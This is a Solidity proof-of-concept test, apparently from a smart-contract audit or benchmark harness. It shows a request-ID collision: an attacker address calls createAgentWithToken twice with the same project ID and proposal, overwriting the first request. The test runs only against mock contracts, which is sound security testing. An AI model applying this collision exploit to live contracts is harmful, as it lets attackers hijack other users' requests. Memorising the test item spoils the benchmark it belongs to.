// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);

        // Admin configures payment token and cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Fund attacker and approve protocol
        mockToken.mint(attacker, 1000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = bytes32(uint256(1));
        string memory prop = "base64Proposal";
        string memory url1 = "https://a.example";
        string memory url2 = "https://b.example";

        // First createAgent succeeds
        vm.prank(attacker);
        bytes32 rid1 = blueprint.createAgentWithToken(pid, prop, address(0), url1, address(mockToken));

        // Second createAgent in same block, same projectId/base64Proposal, different serverURL
        // Harmful outcome claimed: succeeds and returns same requestID, overwriting first request.
        vm.prank(attacker);
        bytes32 rid2 = blueprint.createAgentWithToken(pid, prop, address(0), url2, address(mockToken));

        assertEq(rid1, rid2, "second call did not collide on requestID");
    }
}
